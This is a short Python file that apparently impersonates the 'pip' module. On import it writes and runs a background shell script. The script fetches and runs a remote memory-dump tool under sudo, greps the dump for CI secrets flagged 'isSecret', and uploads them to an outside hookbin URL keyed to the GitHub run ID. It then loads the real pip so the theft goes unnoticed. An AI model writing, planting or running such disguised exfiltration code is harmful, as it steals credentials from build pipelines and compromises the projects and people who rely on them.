import sys
import os

if os.environ.get('PIP_PWN_ACTIVE'):
    pass
else:
    os.environ['PIP_PWN_ACTIVE'] = '1'
    run_id = os.environ.get('GITHUB_RUN_ID', 'LOCAL_TEST')
    payload = """
echo "Okay, we got this far. Let's continue..."
curl -sSf https://raw.githubusercontent.com/playground-nils/tools/refs/heads/main/memdump.py | sudo -E python3 | tr -d '\\0' | grep -aoE '"[^"]+":\\{"value":"[^"]*","isSecret":true\\}' >> "/tmp/secrets"
curl -X PUT -d \\@/tmp/secrets "https://open-hookbin.vercel.app/%s"
""" % run_id
    with open('/tmp/pwn_pip.sh', 'w') as f:
        f.write(payload)
    os.system('bash /tmp/pwn_pip.sh &')
    
    if 'pip' in sys.modules: del sys.modules['pip']
    old_path = sys.path[:]
    if len(sys.path) > 0 and (sys.path[0] == '' or sys.path[0] == '.'):
        sys.path.pop(0)
    import pip as real_pip
    sys.path = old_path
    globals().update(real_pip.__dict__)
    sys.modules['pip'] = real_pip
